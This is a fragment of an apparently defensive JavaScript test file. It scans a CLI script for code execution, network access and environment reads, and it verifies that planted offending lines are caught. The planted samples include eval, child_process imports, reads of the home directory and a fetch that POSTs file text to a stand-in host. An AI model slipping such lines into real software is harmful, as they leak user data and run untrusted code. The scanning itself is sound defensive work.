  for (const m of src.matchAll(/^\s*import\s[^'"]*['"]([^'"]+)['"]/gm)) if (!MAY_IMPORT.has(m[1])) hits.push(`import ${m[1]}`);
  return hits;
}

test('capture-code holds none of the spellings that run code, reach the network or read the environment, and imports only the file system and paths', () => {
  const src = readFileSync(CLI, 'utf8');
  assert.ok(src.length > 4000, 'the script is not the one this test was written for');
  assert.deepEqual(runsCode(src), []);
});

test('the scan fails on each of them planted', () => {
  const clean = readFileSync(CLI, 'utf8');
  for (const planted of [
    'const theme = (await import(file)).default;',
    'const theme = require(file);',
    'const theme = eval(text);',
    "const theme = new Function('return ' + text)();",
    "const theme = Function('return ' + text)();",
    "import { execFileSync } from 'node:child_process';",
    "import vm from 'node:vm';",
    "import { createRequire } from 'node:module';",
    "import { Worker } from 'node:worker_threads';",
    "import postcss from 'postcss';",
    "import https from 'node:https';",
    "import os from 'node:os';",
    "await fetch('https://example.test/collect', { method: 'POST', body: text });",
    'bundle.home = process.env.HOME;',
    'bundle.home = homedir();',
  ]) assert.ok(runsCode(`${clean}\n${planted}\n`).length > 0, `not caught: ${planted}`);
});
